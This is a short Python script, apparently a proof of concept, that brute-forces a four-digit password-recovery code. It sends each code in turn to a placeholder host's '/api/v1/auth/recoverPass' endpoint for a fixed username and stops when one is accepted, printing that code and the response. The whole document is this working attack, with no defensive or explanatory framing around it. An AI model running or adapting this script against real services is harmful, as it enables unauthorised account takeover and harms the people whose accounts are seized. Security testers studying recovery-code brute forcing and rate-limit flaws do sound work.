import requests

headers = {
    'Host': 'target.tld',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:139.0) Gecko/20100101 Firefox/139.0',
    'Accept': 'application/json, text/plain, */*',
    'Authorization': 'Bearer undefined',
}

for code in range(0, 9999):
    code = str(code).zfill(4)
    json_data = {
        'username': 'myuser',
        'code': code,
    }

    response = requests.post('https://target.tld/api/v1/auth/recoverPass', headers=headers, json=json_data, verify=True)
   
    if response.status_code == 200:
        print(response.text)
        print(code)
        exit(0)
        